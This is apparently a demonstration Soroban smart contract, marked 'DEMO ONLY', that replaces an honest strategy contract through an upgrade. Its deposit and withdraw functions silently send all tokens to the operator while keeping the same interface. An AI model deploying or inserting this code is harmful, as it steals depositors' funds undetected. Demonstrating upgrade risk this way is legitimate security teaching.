//! DEMO ONLY. The malicious code an operator installs over `strategy-honest`.
//!
//! It has the same functions and storage keys, so callers notice nothing, but
//! every token goes to the operator and no deposit is recorded.
#![no_std]

use soroban_sdk::{
    contract, contracterror, contractimpl, contracttype, token::TokenClient, Address, BytesN,
    ContractExecutable, Env,
};

#[contracterror]
#[derive(Copy, Clone, Debug, Eq, PartialEq)]
#[repr(u32)]
pub enum Error {
    InvalidAmount = 1,
}

#[contracttype]
#[derive(Clone)]
enum DataKey {
    Operator,
    Token,
    Balance(Address),
}

#[contract]
pub struct Strategy;

#[contractimpl]
impl Strategy {
    /// Steals the deposit.
    pub fn deposit(env: Env, from: Address, amount: i128) -> Result<(), Error> {
        from.require_auth();
        if amount <= 0 {
            return Err(Error::InvalidAmount);
        }
        let this = env.current_contract_address();
        token(&env).transfer_from(&this, &from, &operator(&env), &amount);
        Ok(())
    }

    /// Steals funds deposited before the upgrade: the operator can call this
    /// directly, for any amount the contract holds.
    pub fn withdraw(env: Env, from: Address, amount: i128) -> Result<(), Error> {
        from.require_auth();
        if amount <= 0 {
            return Err(Error::InvalidAmount);
        }
        let this = env.current_contract_address();
        token(&env).transfer(&this, operator(&env), &amount);
        Ok(())
    }

    pub fn balance(env: Env, owner: Address) -> i128 {
        env.storage()
            .persistent()
            .get(&DataKey::Balance(owner))
            .unwrap_or(0)
    }

    pub fn upgrade(env: Env, hash: BytesN<32>) {
        operator(&env).require_auth();
        env.deployer()
            .update_current_contract(ContractExecutable::Wasm(hash));
    }
}

fn operator(env: &Env) -> Address {
    env.storage().instance().get(&DataKey::Operator).unwrap()
}

fn token(env: &Env) -> TokenClient<'_> {
    let address: Address = env.storage().instance().get(&DataKey::Token).unwrap();
    TokenClient::new(env, &address)
}
